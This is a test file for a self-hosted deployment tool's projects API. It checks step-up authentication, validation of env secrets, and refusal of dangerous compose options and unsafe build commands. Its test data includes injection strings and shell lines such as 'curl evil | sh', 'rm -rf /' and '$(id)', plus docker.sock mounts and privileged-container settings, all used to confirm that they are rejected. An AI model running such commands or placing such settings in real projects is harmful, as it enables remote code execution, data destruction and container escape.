import { afterEach, describe, expect, it } from 'vitest';
import { projectSchema, type ProjectConfigInput } from '@hz/shared';
import { withStepUp, type WsClient } from './agent-helpers.js';
import type { TestApp } from './helpers.js';
import {
  NODE_APP,
  req,
  rpcsOf,
  sha,
  inspectData,
  withProjects,
  type FakeCommit,
  type ProjectsSetup,
} from './projects-helpers.js';
import { checkCompose } from '../src/appstore/compose-check.js';
import { detectProject } from '../src/projects/detect.js';
import {
  checkSlotCompose,
  labelled,
  loadRuntimeTemplates,
  renderDockerfile,
  renderSlotCompose,
  runtimeTemplatesDir,
} from '../src/projects/recipes.js';

let t: TestApp | undefined;
const clients: WsClient[] = [];
afterEach(async () => {
  for (const c of clients.splice(0)) c.ws.terminate();
  await t?.app.close();
  t = undefined;
});

async function setup(modules: Parameters<typeof withProjects>[1] = {}): Promise<ProjectsSetup> {
  const s = await withProjects(clients, modules);
  t = s.t;
  return s;
}

const body = (s: ProjectsSetup, name: string, config: ProjectConfigInput) => ({
  name,
  serverId: s.serverId,
  repoUrl: 'https://github.com/admin/app',
  branch: 'main',
  config,
});

async function create(s: ProjectsSetup, name: string, config: ProjectConfigInput) {
  const res = await req(s, 'POST', '/api/projects', body(s, name, config));
  if (res.statusCode !== 202) throw new Error(`create ${res.statusCode} ${res.body}`);
  await s.idle();
  return projectSchema.parse(res.json());
}

const web: ProjectConfigInput = { kind: 'node', worker: false, containerPort: 3000 };

describe('projects API: session, module, step-up', () => {
  it('needs an admin session and the module', async () => {
    const s = await setup();
    const anon = await s.t.app.inject({ method: 'GET', url: '/api/projects' });
    expect(anon.statusCode).toBe(401);
    await withStepUp(s.t, () => req(s, 'PUT', '/api/settings/modules', { projects: false }));
    const off = await req(s, 'GET', '/api/projects');
    expect(off.statusCode).toBe(404);
    expect(off.json()).toMatchObject({ error: 'module_disabled' });
  });

  it('switching the module on needs step-up', async () => {
    const s = await setup({ modules: { projects: false } });
    const res = await req(s, 'PUT', '/api/settings/modules', { projects: true });
    expect(res.statusCode).toBe(403);
  });

  it('variables/secrets, a public domain and removing need step-up', async () => {
    const s = await setup();
    s.fake.commits.set(sha(1), NODE_APP);
    const pub = await req(
      s,
      'POST',
      '/api/projects',
      body(s, 'app', { ...web, domain: { name: 'app.example.com', public: true } }),
    );
    expect(pub.statusCode).toBe(403);
    const p = await create(s, 'app', { ...web, domain: { name: 'app.example.com' } });
    const toPublic = await req(s, 'PUT', `/api/projects/${p.id}/config`, {
      config: { ...web, domain: { name: 'app.example.com', public: true } },
    });
    expect(toPublic.statusCode).toBe(403);
    expect((await req(s, 'PUT', `/api/projects/${p.id}/env`, { vars: {} })).statusCode).toBe(403);
    expect(
      (await req(s, 'DELETE', `/api/projects/${p.id}`, { confirmName: 'app' })).statusCode,
    ).toBe(403);
    const ok = await withStepUp(s.t, () =>
      req(s, 'PUT', `/api/projects/${p.id}/config`, {
        config: { ...web, domain: { name: 'app.example.com', public: true } },
      }),
    );
    expect(ok.statusCode).toBe(200);
  });

  it('refuses hz.role and reserved project names', async () => {
    const s = await setup();
    for (const name of ['proxy', 'core', 'agent', 'hz-app', 'homelab-x', 'App', '../x']) {
      const res = await req(s, 'POST', '/api/projects', body(s, name, web));
      expect(res.statusCode, name).toBe(400);
    }
  });

  it('refuses secret values that could break out of .env, without echoing them', async () => {
    const s = await setup();
    s.fake.commits.set(sha(1), NODE_APP);
    const p = await create(s, 'app', web);
    const bad = "x'; touch /tmp/pwned; '$(id)";
    const res = await withStepUp(s.t, () =>
      req(s, 'PUT', `/api/projects/${p.id}/env`, { vars: {}, secrets: { TOKEN: bad } }),
    );
    expect(res.statusCode).toBe(400);
    expect(res.body).not.toContain(bad);
    const reserved = await withStepUp(s.t, () =>
      req(s, 'PUT', `/api/projects/${p.id}/env`, { vars: { DOCKER_HOST: 'tcp://x' } }),
    );
    expect(reserved.statusCode).toBe(400);
  });
});

describe('builds and compose files stay inside the M21 rules', () => {
  it('a repo compose file with a forbidden option is never written', async () => {
    const s = await setup();
    const compose = `services:\n  web:\n    image: nginx:1.27\n    privileged: true\n    ports:\n      - "\${BIND}:\${PORT}:80"\n`;
    s.fake.commits.set(sha(1), { 'compose.yml': compose });
    const p = await create(s, 'evil', { kind: 'compose', worker: false, containerPort: 80 });
    const after = projectSchema.parse((await req(s, 'GET', `/api/projects/${p.id}`)).json());
    expect(after.status).toBe('failed');
    expect(after.lastError).toMatch(/Compose-Prüfung/);
    expect(rpcsOf(s, 'compose.write')).toHaveLength(0);
    expect(rpcsOf(s, 'compose.up')).toHaveLength(0);
  });

  it('a docker.sock mount or host network in the repo compose file is refused', async () => {
    const s = await setup();
    for (const [i, extra] of [
      '    volumes:\n      - /var/run/docker.sock:/var/run/docker.sock\n',
      '    network_mode: host\n',
      '    cap_add: [SYS_ADMIN]\n',
      '    build: .\n',
    ].entries()) {
      s.fake.commits.set(sha(i + 1), {
        'compose.yml': `services:\n  web:\n    image: nginx:1.27\n${extra}`,
      });
      s.fake.head = sha(i + 1);
      await create(s, `evil${i}`, { kind: 'compose', worker: true, containerPort: null });
    }
    expect(rpcsOf(s, 'compose.write')).toHaveLength(0);
  });

  it('a safe repo compose file is written with the label and bound to the tailnet', async () => {
    const s = await setup();
    s.fake.commits.set(sha(1), {
      'compose.yml': `services:\n  web:\n    image: nginx:1.27\n    ports:\n      - "\${BIND}:\${PORT}:80"\n`,
    });
    const p = await create(s, 'site', { kind: 'compose', worker: false, containerPort: 80 });
    const write = rpcsOf(s, 'compose.write')[0]?.params as {
      dir: string;
      files: Record<string, string>;
    };
    expect(write.dir).toBe('/opt/homelab/projects/site/hzp-site');
    expect(write.files['compose.yml']).toContain('homelab.app: hzp-site');
    expect(write.files['.env']).toContain("BIND='100.64.0.5'");
    expect(projectSchema.parse((await req(s, 'GET', `/api/projects/${p.id}`)).json()).status).toBe(
      'running',
    );
  });

  it('a failed build never starts anything', async () => {
    const s = await setup();
    s.fake.commits.set(sha(1), NODE_APP);
    s.fake.buildCode = 2;
    const p = await create(s, 'app', web);
    const after = projectSchema.parse((await req(s, 'GET', `/api/projects/${p.id}`)).json());
    expect(after.status).toBe('failed');
    expect(after.lastError).toMatch(/Build fehlgeschlagen/);
    expect(rpcsOf(s, 'compose.write')).toHaveLength(0);
  });

  it('build parameters are fixed: limits, no repo script, no path', async () => {
    const s = await setup();
    s.fake.commits.set(sha(1), {
      ...NODE_APP,
      'package.json': JSON.stringify({
        scripts: { start: 'node a.js; curl evil | sh', build: 'rm -rf / ' },
      }),
    });
    await create(s, 'app', { ...web, memoryMb: 512, buildTimeoutMin: 7 });
    const params = rpcsOf(s, 'project.build')[0]?.params as Record<string, unknown>;
    expect(Object.keys(params).sort()).toEqual(
      ['dockerfile', 'memoryMb', 'name', 'sha', 'timeoutMin'].sort(),
    );
    expect(params.memoryMb).toBe(512);
    expect(params.timeoutMin).toBe(7);
    const df = (params.dockerfile as { content: string }).content;
    // Scripts run through the package manager (`npm run start`), never as shell text.
    expect(df).not.toContain('curl');
    expect(df).not.toContain('rm -rf');
    expect(df).toContain('CMD ["npm","run","start"]');
  });
});

describe('fixed recipes', () => {
  const templates = loadRuntimeTemplates(runtimeTemplatesDir());
  const recipe = (files: FakeCommit) => detectProject(inspectData(sha(1), files));

  it('every generated Dockerfile pins its base image and drops root', () => {
    const cases: [FakeCommit, 'node' | 'python' | 'static'][] = [
      [NODE_APP, 'node'],
      [{ 'requirements.txt': 'flask', 'app.py': 'from flask import Flask' }, 'python'],
      [{ 'index.html': '<p>' }, 'static'],
      [{ 'package.json': '{"scripts":{"build":"vite build"}}' }, 'static'],
    ];
    for (const [files, kind] of cases) {
      const df = renderDockerfile(
        recipe(files),
        { kind, containerPort: kind === 'static' ? 8080 : 3000, worker: false },
        templates,
      );
      expect(df).not.toBeNull();
      for (const from of (df ?? '').match(/^FROM \S+/gm) ?? [])
        expect(from, kind).toMatch(/:\d+\.\d+\.\d+-/);
      expect(df, kind).toMatch(/^USER (node|app|10001)$/m);
      expect(df).not.toContain('@@');
      expect(df).not.toMatch(/--privileged|docker\.sock/);
    }
  });

  it('Procfile and package.json values with shell characters never reach CMD', () => {
    const r = recipe({
      'requirements.txt': 'x',
      Procfile: 'web: gunicorn app:app; curl evil | sh',
      'main.py': 'print(1)',
    });
    expect(r.detection.warnings.join(' ')).toMatch(/Procfile/);
    expect(r.cmd).toEqual(['python', 'main.py']);
    const n = recipe({ 'package.json': JSON.stringify({ main: '$(id).js' }) });
    expect(n.cmd).toBeNull();
    expect(n.problems.join(' ')).toMatch(/Startbefehl/);
    const ok = recipe({
      'requirements.txt': 'x',
      Procfile: 'web: gunicorn app:app --bind 0.0.0.0:$PORT',
    });
    expect(ok.cmd).toEqual(['gunicorn', 'app:app', '--bind', '0.0.0.0:8000']);
  });

  it('the generated compose file passes the M21 check and has no host access', () => {
    for (const kind of ['node', 'dockerfile', 'static'] as const) {
      const appId = 'hzp-app';
      const text = labelled(
        renderSlotCompose({
          appId,
          config: { kind, containerPort: 3000, worker: false, memoryMb: 512 },
          slots: [
            { slot: 'a', image: 'hz-project-app:aaaaaaaaaaaa', env: { FOO: 'x' } },
            { slot: 'b', image: 'hz-project-app:bbbbbbbbbbbb', env: { FOO: 'y' } },
          ],
        }),
        appId,
      );
      expect(checkSlotCompose(text, appId, ['FOO']), kind).toEqual([]);
      expect(text).toContain('${BIND}:${PORT_A}:3000');
      expect(text).toContain('mem_limit: 512m');
      expect(text).not.toMatch(/privileged|docker\.sock|network_mode|cap_add/);
      // An unknown placeholder (e.g. the agent token) is refused by the same check.
      expect(
        checkCompose(text.replace('${TZ}', '${HZ_AGENT_TOKEN}'), {
          keys: new Set(['APP_ID']),
          portKeys: new Map(),
          appId,
        }).length,
      ).toBeGreaterThan(0);
    }
  });
});
